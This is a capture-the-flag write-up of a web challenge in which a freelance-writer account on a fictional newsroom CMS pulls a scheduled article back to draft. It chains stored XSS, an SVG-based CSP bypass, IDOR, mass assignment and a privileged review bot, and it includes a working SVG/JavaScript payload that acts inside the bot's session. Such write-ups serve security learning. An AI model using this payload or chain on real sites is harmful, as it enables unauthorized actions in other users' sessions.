# Hold the Front Page

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | web |
| Points | 300 (44 solves) |
| Flag | `HLB2026{...}` |

> Serez-vous en mesure de stopper la publication de ce torchon diffamatoire ?
>
> `pigiste_invite` / `pigiste2026`

A newspaper is about to publish a smear piece, and we have to stop it. The instance exposes two sites: the public paper, *La Vigie Valdorienne*, on port 80, and its internal newsroom, *La Vigie Studio*, on port 81. The credentials log us into the Studio as a freelance writer (role `pigiste`), the lowest role in the newsroom.

The article to stop is "Varelia démasquée" by Delphine Ancel, on the `investigation` desk. It is scheduled, not published yet. Pulling it back to draft before it goes out is enough: the public homepage then shows the flag.

## Mapping the Studio

We started by walking through every page a freelancer can reach and noting what each one checks.

| Endpoint | What it does | What we found |
|---|---|---|
| `login.php` | login | solid: no SQL injection, no bypass |
| `draft.php?id=` | reads an article | **IDOR**: any article is readable by ID |
| `edit.php?id=` | edits an article | only the author can edit (403 otherwise) |
| `compte.php` | profile | **mass assignment** on `deskMemberships[]`, but not on `role` |
| `media.php` | media library and upload | accepts SVG files, small per-session quota |
| `submit.php` | sends a draft for review | **no ownership check**, and it wakes up a bot |
| `schedule.php` | schedules or holds an article | checked by role **and** desk |
| `feed.php?id=` | article metadata as JSON | **IDOR**: ID, status, desk, author |

The interesting one is `schedule.php` with `action=hold`: that's the action that takes an article out of the schedule. It checks things in this order:

1. the CSRF token;
2. the article exists;
3. the user's role is `chef` (editor in chief);
4. the user belongs to the article's desk.

As a `pigiste`, we fail at step 3. We can't give ourselves the `chef` role either: `compte.php` lets us change our desks but ignores `role`. So we needed someone who already is a chef to make the request for us.

## Running JavaScript in the Studio

Our own drafts were the obvious place to start. `edit.php` saves the article body, and `draft.php` renders it as raw HTML in the preview. Only `<script>` tags are removed; every other tag, including `<iframe>`, goes through.

That isn't enough on its own, because the Studio's PHP pages send a Content Security Policy that blocks inline JavaScript:

```text
script-src-attr 'none'; script-src-elem 'self'; frame-src 'self'
```

Event handlers like `onerror` are dead, and scripts must come from the Studio itself. But `frame-src 'self'` still allows iframes pointing back at the Studio.

The way through was the media library. `media.php` accepts SVG files and serves them from `/media/` as `image/svg+xml`, **without any CSP header**. An SVG file can carry a `<script>` element. Opened as a document, for example inside an iframe, that script runs, and it runs on the Studio's own origin, so it can call every Studio page with the visitor's cookies.

So the plan became:

1. upload an SVG containing our script;
2. put `<iframe src="/media/<our-file>.svg">` in the body of one of our drafts;
3. get a chef to open that draft.

## Getting the editor in chief to look

Step 3 turned out to be built in. When a draft goes through `submit.php`, a bot playing Roland Solari (`r.solari`, role `chef`) opens it in a headless browser a few seconds later, the way an editor would review a submission. Our iframe loads, and the SVG's script runs inside the chef's session.

Since we couldn't see what the bot saw, we needed a way to get results back. The payload reports through the media library: it uploads a tiny GIF whose caption holds the information we want, and we read the caption afterwards from our own freelancer account. The GIF is a minimal 14-byte file, just enough to pass the image check.

## Finding the article

To hold the article, we needed its ID. `feed.php?id=` returns metadata for any article without checking who's asking, so the payload goes through the articles listed on the chef's dashboard and keeps the one whose status is neither `draft` nor `published`. That's the scheduled one:

```text
01M0W10FHM96E9ZYW5V4CEQD7Z  "Varelia démasquée"  desk: investigation  status: scheduled
```

## The desk check

The first full run failed. Running as the chef, `schedule.php` answered:

```json
{"error":"desk","desk":"investigation"}
```

Roland Solari is a chef, but only on the `economie`, `international` and `politique` desks. The article belongs to `investigation`, so step 4 of the gate stopped him.

This is where the mass assignment comes back. `compte.php` accepts an array of `deskMemberships[]` and saves whatever it receives. Our payload, running as the chef, posts his own profile form with one extra desk:

```text
deskMemberships[]=economie&deskMemberships[]=international&deskMemberships[]=politique&deskMemberships[]=investigation
```

After that, he passes every check in `schedule.php`.

## Holding the article

The draft page of the scheduled article contains a hidden form pointing to `schedule.php`. The payload fetches that page, copies the form's fields (`csrf`, `id`, `action=hold`), and posts them:

```json
{"ok":true,"status":"draft"}
```

The article goes back to `draft` with no publication date, and the public homepage now says:

> La rédaction a retiré « Varelia démasquée » avant bouclage. La publication n'a pas eu lieu. `HLB2026{...}`

## The payload

Here is the SVG we uploaded, trimmed to the two steps that matter and slightly simplified: the original read the chef's display name from his profile instead of hardcoding it, and reported each step through the caption trick described above.

```html
<svg xmlns="http://www.w3.org/2000/svg"><script>
//<![CDATA[
(async function () {
  var T = '01M0W10FHM96E9ZYW5V4CEQD7Z';               // the scheduled article
  function csrf(html) {                              // CSRF token from a page's meta tag
    var m = html.match(/content="([a-f0-9]{32})"/);
    return m ? m[1] : '';
  }

  // 1. As the chef, add the "investigation" desk to his own profile.
  var profile = await (await fetch('/compte.php', { credentials: 'include' })).text();
  await fetch('/compte.php', {
    method: 'POST', credentials: 'include',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'csrf=' + csrf(profile) + '&display=Roland%20Solari' +
          '&deskMemberships[]=economie&deskMemberships[]=international' +
          '&deskMemberships[]=politique&deskMemberships[]=investigation',
  });

  // 2. Replay the hidden hold form from the article's draft page.
  var page = await (await fetch('/draft.php?id=' + T, { credentials: 'include' })).text();
  var at = page.indexOf('schedule.php');
  var form = page.slice(page.lastIndexOf('<form', at), page.indexOf('</form>', at));
  var fields = {};
  (form.match(/<(?:input|button)\b[^>]*>/gi) || []).forEach(function (tag) {
    var n = tag.match(/\bname="([^"]+)"/), v = tag.match(/\bvalue="([^"]*)"/);
    if (n) fields[n[1]] = v ? v[1] : '';
  });
  fields.csrf = csrf(page);
  fields.id = T;
  await fetch('/schedule.php', {
    method: 'POST', credentials: 'include',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams(fields).toString(),
  });
})();
//]]>
</script></svg>
```

Why each part is there:

- `credentials: 'include'` sends the chef's session cookie with every request. That's the whole point of running inside his browser.
- The CSRF token is read fresh from each page before posting, because every form checks it.
- The hold form is copied from the page instead of written by hand, so we send exactly the fields the server expects, including any hidden one we didn't know about.

The instance resets on a timer and wipes uploads and edits, so the whole chain has to run in one go: upload the SVG, put the iframe in a draft, submit it, and wait for the bot.

## The chain in short

1. **Stored XSS**: the article preview renders our HTML as is.
2. **CSP bypass**: SVG files from `/media/` have no CSP, and an iframe loads them on the same origin.
3. **Privileged trigger**: submitting any draft makes the editor-in-chief bot open it.
4. **IDOR**: `feed.php` tells us which article is scheduled.
5. **Mass assignment**: the chef adds himself to the `investigation` desk.
6. **Hold**: the replayed form sends the article back to draft.

The CSP did its job on the PHP pages. It just wasn't sent on the files served from `/media/`.
